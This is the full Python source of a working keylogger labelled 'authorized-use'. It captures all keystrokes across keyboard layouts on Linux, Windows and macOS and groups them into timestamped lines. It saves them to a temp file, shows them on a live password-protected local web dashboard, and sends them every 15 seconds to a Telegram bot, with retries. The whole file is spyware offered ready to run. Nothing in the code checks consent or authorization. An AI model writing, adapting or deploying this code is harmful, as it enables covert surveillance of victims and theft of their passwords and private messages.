#!/usr/bin/env python3
"""
Authorized-use keylogger (layout-aware, line-grouped logs).

- Linux/X11: translates keycodes through libxkbcommon + XRecord, so non-Latin
  layouts (Persian, Arabic, Russian, etc.) come through as the actual typed
  characters, with layout switching respected.
- Windows/macOS (or Linux fallback): uses pynput.
- Groups keystrokes into readable lines (one timestamp per line).
- Live dashboard: http://localhost:8428/ (Basic auth, password from CONFIG)
- Telegram delivery with 24h retry on failure.
- Deletes temp log entries older than 24h.

Linux deps:
    sudo apt install python3-xlib libxkbcommon-x11-0
    pip install requests
Windows/macOS deps:
    pip install requests pynput
Usage:
    python3 keylogger.py
    Open http://localhost:8428/
    Send /start to the Telegram bot once so chat_id can be resolved.
"""

import base64
import collections
import ctypes
import ctypes.util
import hmac
import json
import os
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

try:
    import requests
except ImportError:
    raise SystemExit("pip install requests")

# ---------------------------- CONFIG ----------------------------
TELEGRAM_TOKEN = ""
TELEGRAM_CHAT_ID = None                # auto-detected from getUpdates when None
TELEGRAM_RETRY_SECONDS = 24 * 60 * 60  # retry after 24h on failure
TELEGRAM_BATCH_SECONDS = 15            # normal flush cadence
TELEGRAM_MAX_LEN = 4000                # Telegram message chunk size

LOCAL_HOST = "127.0.0.1"
LOCAL_PORT = 8428
LOCAL_PASSWORD = "ssh!#@4w"            # any username, this password

LOG_PATH = os.path.join(tempfile.gettempdir(), "keylog_lines.jsonl")
LOG_TTL_SECONDS = 24 * 60 * 60
CLEANUP_INTERVAL = 60 * 60
RECENT_LIMIT = 2000
LINE_IDLE_FLUSH = 8.0                  # commit current line after this idle time

# ----------------------- KEYSYM CONSTANTS -----------------------
MODIFIER_KEYSYMS = set(range(0xFFE1, 0xFFEF)) | {
    0xFE03,  # ISO_Level3_Shift (AltGr)
    0xFE11,  # ISO_Level5_Shift
    0xFF7E,  # Mode_switch
    0xFF7F,  # Num_Lock
    0xFF20,  # Multi_key
    0xFE08, 0xFE09, 0xFE0C, 0xFE0E,  # ISO group switch keys
    0xFFE5,  # Caps_Lock
}
NAV_KEYSYMS = {
    0xFF50,  # Home
    0xFF51,  # Left
    0xFF52,  # Up
    0xFF53,  # Right
    0xFF54,  # Down
    0xFF55,  # Page_Up
    0xFF56,  # Page_Down
    0xFF57,  # End
    0xFF63,  # Insert
    0xFF13,  # Pause
    0xFF14,  # Scroll_Lock
}
SPECIAL_KEYSYMS = {
    0xFF0D: "Enter",      # Return
    0xFF8D: "Enter",      # KP_Enter
    0xFF08: "Backspace",  # BackSpace
    0xFF09: "Tab",
    0xFE20: "Tab",        # ISO_Left_Tab (Shift+Tab)
    0xFF1B: "Esc",
    0xFFFF: "Del",
    0xFF9F: "Del",        # KP_Delete
}
FKEY_FIRST = 0xFFBE       # F1
FKEY_LAST = 0xFFD2        # F21

# ---------------------------- STATE -----------------------------
STOP = threading.Event()
HTTP = requests.Session()


def log(msg: str) -> None:
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)


# ------------------------- LINE PROCESSOR -----------------------
class Processor:
    """Turns a stream of key events into readable, timestamped lines."""

    def __init__(self):
        self.lock = threading.Lock()
        self.buf = []                 # current line as list of chars/tokens
        self.line_start = None
        self.last_key = time.time()
        self.recent = collections.deque(maxlen=RECENT_LIMIT)
        self.pending = []             # entries not yet sent to Telegram

    # ---------- public capture API ----------
    def touch(self):
        with self.lock:
            self.last_key = time.time()

    def text(self, s: str):
        if not s:
            return
        with self.lock:
            now = time.time()
            if self.line_start is None:
                self.line_start = now
            for ch in s:
                if ch in "\r\n":
                    continue
                if ord(ch) < 32 and ch != "\t":
                    continue
                self.buf.append(ch)
            self.last_key = now

    def token(self, tok: str):
        with self.lock:
            now = time.time()
            if self.line_start is None:
                self.line_start = now
            self.buf.append(tok)
            self.last_key = now

    def backspace(self):
        with self.lock:
            now = time.time()
            self.last_key = now
            if not self.buf:
                return
            seg = self.buf.pop()
            if seg.startswith("[") and seg.endswith("]"):
                pass
            elif len(seg) > 1:
                self.buf.append(seg[:-1])
            if not self.buf:
                self.line_start = None

    def enter(self):
        with self.lock:
            now = time.time()
            self.last_key = now
            if self.buf:
                ts = self.line_start or now
                self._commit_locked(ts, "".join(self.buf))
                self.buf.clear()
                self.line_start = None
            else:
                self._commit_locked(now, "[Enter]")

    def special(self, name: str):
        if name == "Enter":
            self.enter()
        elif name == "Backspace":
            self.backspace()
        else:
            self.token(f"[{name}]")

    @staticmethod
    def _combo_base(sym: int, text: str, name: str) -> str:
        if 0x20 <= sym <= 0x7E:
            return chr(sym).lower()
        if text:
            t = text.strip()
            if len(t) == 1:
                o = ord(t)
                if 1 <= o <= 26:
                    return chr(o + 96)
                if 32 <= o < 127:
                    return t.lower()
                return t
        if name:
            return name.lower()
        return "?"

    def handle_keysym(self, sym: int, text: str, ctrl: bool, alt: bool, name: str):
        if sym == 0 or sym in MODIFIER_KEYSYMS:
            return
        self.touch()
        if sym in NAV_KEYSYMS:
            return

        mods = ("Ctrl+" if ctrl else "") + ("Alt+" if alt else "")

        special = SPECIAL_KEYSYMS.get(sym)
        if special is None and FKEY_FIRST <= sym <= FKEY_LAST:
            special = f"F{sym - FKEY_FIRST + 1}"
        if special is not None:
            if mods:
                self.token(f"[{mods}{special}]")
            else:
                self.special(special)
            return

        if not text:
            if name.startswith("dead_") or name in ("", "NoSymbol"):
                return

        if ctrl or alt:
            base = self._combo_base(sym, text, name)
            self.token(f"[{mods}{base}]")
            return

        if text:
            self.text(text)
            return

        if name and not name.startswith("0x"):
            self.token(f"[{name}]")

    # ---------- internals ----------
    def _commit_locked(self, ts: float, text: str):
        if not text:
            return
        entry = {"ts": ts, "text": text}
        self.recent.append(entry)
        self.pending.append(entry)
        try:
            with open(LOG_PATH, "a", encoding="utf-8") as f:
                f.write(json.dumps(entry, ensure_ascii=False) + "\n")
        except OSError as e:
            log(f"log write error: {e}")

    def flush_idle(self):
        now = time.time()
        with self.lock:
            if self.buf and now - self.last_key >= LINE_IDLE_FLUSH:
                self._commit_locked(self.line_start or now, "".join(self.buf))
                self.buf.clear()
                self.line_start = None

    def seed_from_file(self):
        if not os.path.exists(LOG_PATH):
            return
        with self.lock:
            try:
                with open(LOG_PATH, "r", encoding="utf-8") as f:
                    tail = collections.deque(f, maxlen=RECENT_LIMIT)
                cutoff = time.time() - LOG_TTL_SECONDS
                for line in tail:
                    try:
                        rec = json.loads(line)
                    except Exception:
                        continue
                    if (isinstance(rec, dict) and "text" in rec
                            and rec.get("ts", 0) >= cutoff):
                        self.recent.append(rec)
            except OSError as e:
                log(f"seed error: {e}")

    def cleanup_old(self):
        cutoff = time.time() - LOG_TTL_SECONDS
        tmp = LOG_PATH + ".tmp"
        with self.lock:
            if os.path.exists(LOG_PATH):
                try:
                    kept = []
                    with open(LOG_PATH, "r", encoding="utf-8") as f:
                        for line in f:
                            try:
                                if json.loads(line).get("ts", 0) >= cutoff:
                                    kept.append(line)
                            except Exception:
                                continue
                    with open(tmp, "w", encoding="utf-8") as f:
                        f.writelines(kept)
                    os.replace(tmp, LOG_PATH)
                except OSError as e:
                    log(f"cleanup error: {e}")
            self.recent = collections.deque(
                (e for e in self.recent if e.get("ts", 0) >= cutoff),
                maxlen=RECENT_LIMIT,
            )

    def snapshot(self):
        with self.lock:
            current = None
            if self.buf:
                current = {
                    "ts": self.line_start or time.time(),
                    "text": "".join(self.buf),
                }
            return list(self.recent), current


# ----------------------- X11/XKB KEY SOURCE ---------------------
def _load_lib(*names):
    for n in names:
        if not n:
            continue
        try:
            return ctypes.CDLL(n)
        except OSError:
            continue
    raise RuntimeError(f"shared library not found: {names}")


def _bind(lib, name, restype, argtypes):
    fn = getattr(lib, name)
    fn.restype = restype
    fn.argtypes = argtypes
    return fn


class X11KeySource(threading.Thread):
    """XRecord listener translating keycodes through xkbcommon."""

    def __init__(self, processor: Processor):
        super().__init__(daemon=True, name="x11-keys")
        self.p = processor
        self._setup()

    def _setup(self):
        from Xlib import X, display
        from Xlib.ext import record
        from Xlib.protocol import rq

        self._X = X
        self._rq = rq
        self._record = record

        self.record_dpy = display.Display()
        self.ctx = self.record_dpy.record_create_context(
            0,
            [record.AllClients],
            [{
                "core_requests": (0, 0),
                "core_replies": (0, 0),
                "ext_requests": (0, 0, 0, 0),
                "ext_replies": (0, 0, 0, 0),
                "delivered_events": (0, 0),
                "device_events": (X.KeyPress, X.KeyRelease),
                "errors": (0, 0),
                "client_started": False,
                "client_died": False,
            }],
        )

        x11 = _load_lib(ctypes.util.find_library("X11"), "libX11.so.6")
        x11x = _load_lib(ctypes.util.find_library("X11-xcb"), "libX11-xcb.so.1")
        xkbc = _load_lib(
            ctypes.util.find_library("xkbcommon-x11"), "libxkbcommon-x11.so.0"
        )
        xkb = _load_lib(ctypes.util.find_library("xkbcommon"), "libxkbcommon.so.0")

        self._xopen = _bind(x11, "XOpenDisplay", ctypes.c_void_p, [ctypes.c_char_p])
        self._get_xcb = _bind(
            x11x, "XGetXCBConnection", ctypes.c_void_p, [ctypes.c_void_p]
        )

        ctx_new = _bind(xkb, "xkb_context_new", ctypes.c_void_p, [ctypes.c_int])
        setup_ext = _bind(
            xkbc,
            "xkb_x11_setup_xkb_extension",
            ctypes.c_int,
            [
                ctypes.c_void_p, ctypes.c_uint16, ctypes.c_uint16, ctypes.c_int,
                ctypes.POINTER(ctypes.c_uint16), ctypes.POINTER(ctypes.c_uint16),
                ctypes.POINTER(ctypes.c_uint8), ctypes.POINTER(ctypes.c_uint8),
            ],
        )
        get_dev = _bind(
            xkbc, "xkb_x11_get_core_keyboard_device_id",
            ctypes.c_int32, [ctypes.c_void_p],
        )
        new_keymap = _bind(
            xkbc, "xkb_x11_keymap_new_from_device",
            ctypes.c_void_p,
            [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_int32, ctypes.c_int],
        )
        state_new = _bind(xkb, "xkb_state_new", ctypes.c_void_p, [ctypes.c_void_p])

        self.xkb_state_update_key = _bind(
            xkb, "xkb_state_update_key", ctypes.c_int,
            [ctypes.c_void_p, ctypes.c_uint32, ctypes.c_int],
        )
        self.xkb_state_key_get_one_sym = _bind(
            xkb, "xkb_state_key_get_one_sym", ctypes.c_uint32,
            [ctypes.c_void_p, ctypes.c_uint32],
        )
        self.xkb_state_key_get_utf8 = _bind(
            xkb, "xkb_state_key_get_utf8", ctypes.c_int,
            [ctypes.c_void_p, ctypes.c_uint32, ctypes.c_char_p, ctypes.c_size_t],
        )
        self.xkb_keysym_get_name = _bind(
            xkb, "xkb_keysym_get_name", ctypes.c_int,
            [ctypes.c_uint32, ctypes.c_char_p, ctypes.c_size_t],
        )

        self.dpy = self._xopen(None)
        if not self.dpy:
            raise RuntimeError("XOpenDisplay failed")
        conn = self._get_xcb(self.dpy)
        if not conn:
            raise RuntimeError("XGetXCBConnection failed")

        ctx = ctx_new(0)
        if not ctx:
            raise RuntimeError("xkb_context_new failed")

        maj = ctypes.c_uint16()
        minr = ctypes.c_uint16()
        base_ev = ctypes.c_uint8()
        base_err = ctypes.c_uint8()
        if not setup_ext(
            conn, 1, 0, 0,
            ctypes.byref(maj), ctypes.byref(minr),
            ctypes.byref(base_ev), ctypes.byref(base_err),
        ):
            raise RuntimeError("xkb_x11_setup_xkb_extension failed")

        dev = get_dev(conn)
        if dev < 0:
            raise RuntimeError("cannot resolve core keyboard device")
        keymap = new_keymap(ctx, conn, dev, 0)
        if not keymap:
            raise RuntimeError("xkb_x11_keymap_new_from_device failed")
        self.state = state_new(keymap)
        if not self.state:
            raise RuntimeError("xkb_state_new failed")

    def _press(self, event):
        keycode = event.detail
        self.xkb_state_update_key(self.state, keycode, 1)  # XKB_KEY_DOWN

        sym = int(self.xkb_state_key_get_one_sym(self.state, keycode))

        buf = ctypes.create_string_buffer(64)
        n = self.xkb_state_key_get_utf8(self.state, keycode, buf, 64)
        text = buf.raw[:n].decode("utf-8", "replace") if n > 0 else ""

        name = ""
        if not text:
            nb = ctypes.create_string_buffer(64)
            self.xkb_keysym_get_name(sym, nb, 64)
            name = nb.value.decode("ascii", "replace")

        ctrl = bool(event.state & self._X.ControlMask)
        alt = bool(event.state & self._X.Mod1Mask)
        self.p.handle_keysym(sym, text, ctrl, alt, name)

    def _release(self, event):
        self.xkb_state_update_key(self.state, event.detail, 0)  # XKB_KEY_UP

    def _callback(self, reply):
        if reply.category == self._record.StartOfData:
            return
        if reply.category != self._record.FromServer:
            return
        if reply.client_swapped:
            return
        data = reply.data
        while data:
            event, data = self._rq.EventField(None).parse_binary_value(
                data, self.record_dpy.display, None, None
            )
            if event.type == self._X.KeyPress:
                self._press(event)
            elif event.type == self._X.KeyRelease:
                self._release(event)

    def run(self):
        try:
            self.record_dpy.record_enable_context(self.ctx, self._callback)
        except Exception as e:
            log(f"XRecord listener stopped: {e}")


# ---------------------- PYNPUT KEY SOURCE -----------------------
class PynputKeySource(threading.Thread):
    """Fallback for Windows/macOS (and Linux when X11 is unavailable)."""

    def __init__(self, processor: Processor):
        super().__init__(daemon=True, name="pynput-keys")
        self.p = processor
        self.ctrl = False
        self.alt = False

    def run(self):
        try:
            from pynput import keyboard
        except ImportError:
            log("pynput not installed; install with: pip install pynput")
            return

        ctrl_keys = {keyboard.Key.ctrl, keyboard.Key.ctrl_l, keyboard.Key.ctrl_r}
        alt_keys = {keyboard.Key.alt, keyboard.Key.alt_l, keyboard.Key.alt_r}
        shift_keys = {
            keyboard.Key.shift, keyboard.Key.shift_l, keyboard.Key.shift_r,
        }
        ignored = {
            keyboard.Key.up, keyboard.Key.down,
            keyboard.Key.left, keyboard.Key.right,
            keyboard.Key.page_up, keyboard.Key.page_down,
            keyboard.Key.home, keyboard.Key.end,
        }

        def combo_base(key):
            ch = getattr(key, "char", None)
            if ch and len(ch) == 1:
                o = ord(ch)
                if 1 <= o <= 26:
                    return chr(o + 96)
                if 32 <= o < 127:
                    return ch.lower()
            return getattr(key, "name", "") or "?"

        def on_press(key):
            if key in ctrl_keys:
                self.ctrl = True
                return
            if key in alt_keys:
                self.alt = True
                return
            if key in shift_keys:
                return
            if key in ignored:
                self.p.touch()
                return

            mods = ("Ctrl+" if self.ctrl else "") + ("Alt+" if self.alt else "")
            name = getattr(key, "name", None)

            if name == "enter":
                if mods:
                    self.p.token(f"[{mods}Enter]")
                else:
                    self.p.enter()
                return
            if name == "backspace":
                if mods:
                    self.p.token(f"[{mods}Backspace]")
                else:
                    self.p.backspace()
                return
            if name == "tab":
                self.p.token(f"[{mods}Tab]")
                return
            if name == "esc":
                self.p.token(f"[{mods}Esc]")
                return
            if name == "delete":
                self.p.token(f"[{mods}Del]")
                return
            if name and len(name) >= 2 and name[0] == "f" and name[1:].isdigit():
                self.p.token(f"[{mods}{name.upper()}]")
                return

            ch = getattr(key, "char", None)
            if ch:
                if ord(ch) < 32:
                    if self.ctrl and 1 <= ord(ch) <= 26:
                        self.p.token(f"[Ctrl+{chr(ord(ch) + 96)}]")
                    return
                if self.ctrl or self.alt:
                    self.p.token(f"[{mods}{ch.lower()}]")
                else:
                    self.p.text(ch)
                return

            if name:
                self.p.token(f"[{mods}{name.capitalize()}]")

        def on_release(key):
            if key in ctrl_keys:
                self.ctrl = False
            elif key in alt_keys:
                self.alt = False

        listener = keyboard.Listener(on_press=on_press, on_release=on_release)
        listener.start()
        while not STOP.is_set():
            time.sleep(0.2)
        listener.stop()


# --------------------------- TELEGRAM ---------------------------
CHAT_ID = TELEGRAM_CHAT_ID


def resolve_chat_id():
    global CHAT_ID
    if CHAT_ID is not None:
        return CHAT_ID
    try:
        r = HTTP.get(
            f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/getUpdates",
            timeout=15,
        )
        data = r.json()
        if data.get("ok"):
            for upd in reversed(data.get("result", [])):
                msg = (upd.get("message") or upd.get("edited_message")
                       or upd.get("channel_post"))
                chat = (msg or {}).get("chat")
                if chat and chat.get("id") is not None:
                    CHAT_ID = chat["id"]
                    log(f"Telegram chat_id resolved: {CHAT_ID}")
                    return CHAT_ID
    except Exception as e:
        log(f"getUpdates error: {e}")
    return None


def send_telegram(text: str) -> bool:
    chat_id = resolve_chat_id()
    if chat_id is None:
        log("No chat_id yet - send /start to the bot; next retry in 24h")
        return False
    try:
        r = HTTP.post(
            f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage",
            json={"chat_id": chat_id, "text": text,
                  "disable_web_page_preview": True},
            timeout=20,
        )
        if r.ok and r.json().get("ok"):
            return True
        log(f"Telegram rejected message ({r.status_code}): {r.text[:200]}")
        return False
    except Exception as e:
        log(f"Telegram send error: {e}")
        return False


def fmt_entry(e: dict) -> str:
    ts = time.strftime("%H:%M:%S", time.localtime(e["ts"]))
    return f"[{ts}] {e['text']}\n"


def telegram_worker(p: Processor) -> None:
    next_attempt = 0.0
    while not STOP.is_set():
        if time.time() >= next_attempt:
            with p.lock:
                pending = list(p.pending)
            if pending:
                payload = "".join(fmt_entry(e) for e in pending)
                ok = True
                for i in range(0, len(payload), TELEGRAM_MAX_LEN):
                    if not send_telegram(payload[i:i + TELEGRAM_MAX_LEN]):
                        ok = False
                        break
                if ok:
                    with p.lock:
                        del p.pending[:len(pending)]
                else:
                    next_attempt = time.time() + TELEGRAM_RETRY_SECONDS
                    log("Telegram flush failed; next retry in 24h")
        STOP.wait(TELEGRAM_BATCH_SECONDS)


# ------------------------ HOUSEKEEPING --------------------------
def cleanup_worker(p: Processor) -> None:
    while not STOP.is_set():
        p.cleanup_old()
        STOP.wait(CLEANUP_INTERVAL)


def idle_worker(p: Processor) -> None:
    """Commit the in-progress line after a short idle gap."""
    while not STOP.is_set():
        p.flush_idle()
        STOP.wait(1.0)


# -------------------------- DASHBOARD ---------------------------
DASHBOARD_HTML = """<!doctype html>
<html><head><meta charset="utf-8"><title>Live keylog</title>
<style>
body{background:#0d0d0d;color:#e0e0e0;font-family:ui-monospace,monospace;margin:16px}
h3{margin:0 0 8px;font-weight:600}
#log{white-space:pre-wrap;word-break:break-all;height:85vh;overflow:auto;
     border:1px solid #333;padding:10px;background:#111;line-height:1.45}
.ts{color:#6a9955}
.cur{color:#dcdcaa}
</style></head><body>
<h3>Live keylog</h3>
<div id="log"></div>
<script>
function esc(s){return s.replace(/&/g,'&amp;').replace(/</g,'&lt;')}
async function poll(){
  try{
    const r = await fetch('logs',{cache:'no-store'});
    if(r.status!==200) return;
    const d = await r.json();
    const el = document.getElementById('log');
    let out='';
    for(const e of (d.lines||[])){
      const t=new Date(e.ts*1000).toLocaleTimeString();
      out+=`<span class="ts">[${t}]</span> ${esc(e.text)}\\n`;
    }
    if(d.current){
      const t=new Date(d.current.ts*1000).toLocaleTimeString();
      out+=`<span class="ts">[${t}]</span> <span class="cur">${esc(d.current.text)}_</span>`;
    }
    el.innerHTML=out;
    el.scrollTop=el.scrollHeight;
  }catch(e){}
}
setInterval(poll,2000);
poll();
</script></body></html>"""


class Handler(BaseHTTPRequestHandler):
    server_version = "Keylog/2.0"
    processor = None  # injected

    def log_message(self, fmt, *args):
        return

    def _authorized(self) -> bool:
        hdr = self.headers.get("Authorization", "")
        if hdr.startswith("Basic "):
            try:
                decoded = base64.b64decode(hdr[6:]).decode("utf-8", "replace")
                _, _, pw = decoded.partition(":")
                return hmac.compare_digest(pw, LOCAL_PASSWORD)
            except Exception:
                return False
        return False

    def _challenge(self):
        self.send_response(401)
        self.send_header("WWW-Authenticate", 'Basic realm="keylog"')
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.end_headers()
        self.wfile.write(b"Authentication required")

    def _send(self, body: bytes, ctype: str):
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        if not self._authorized():
            self._challenge()
            return
        path = self.path.split("?", 1)[0]
        if path == "/logs":
            lines, current = self.processor.snapshot()
            body = json.dumps({"lines": lines, "current": current},
                              ensure_ascii=False).encode("utf-8")
            self._send(body, "application/json; charset=utf-8")
        elif path == "/":
            self._send(DASHBOARD_HTML.encode("utf-8"), "text/html; charset=utf-8")
        else:
            self.send_response(404)
            self.end_headers()


def dashboard_worker(p: Processor) -> None:
    Handler.processor = p
    try:
        srv = ThreadingHTTPServer((LOCAL_HOST, LOCAL_PORT), Handler)
    except OSError as e:
        log(f"Dashboard failed to bind {LOCAL_HOST}:{LOCAL_PORT}: {e}")
        return
    log(f"Dashboard: http://{LOCAL_HOST}:{LOCAL_PORT}/ "
        f"(any user, password: {LOCAL_PASSWORD})")
    srv.serve_forever()


# ----------------------------- MAIN -----------------------------
def start_key_source(p: Processor) -> bool:
    if sys.platform.startswith("linux") and os.environ.get("DISPLAY"):
        try:
            X11KeySource(p).start()
            log("Key source: X11/XRecord + xkbcommon (layout-aware)")
            return True
        except Exception as e:
            log(f"X11/XKB unavailable ({e}); falling back to pynput")
    try:
        PynputKeySource(p).start()
        log("Key source: pynput (fallback)")
        return True
    except Exception as e:
        log(f"No key source available: {e}")
        return False


def main() -> None:
    p = Processor()
    p.seed_from_file()
    if not start_key_source(p):
        return

    for target, name in (
        (telegram_worker, "telegram"),
        (cleanup_worker, "cleanup"),
        (idle_worker, "idle"),
        (dashboard_worker, "dashboard"),
    ):
        threading.Thread(
            target=target, args=(p,), daemon=True, name=name
        ).start()

    log("Keylogger running. Ctrl+C to stop.")
    try:
        while not STOP.is_set():
            time.sleep(0.5)
    except KeyboardInterrupt:
        log("Stopping...")
    finally:
        STOP.set()
        with p.lock:
            if p.buf:
                p._commit_locked(p.line_start or time.time(), "".join(p.buf))
                p.buf.clear()


if __name__ == "__main__":
    main()
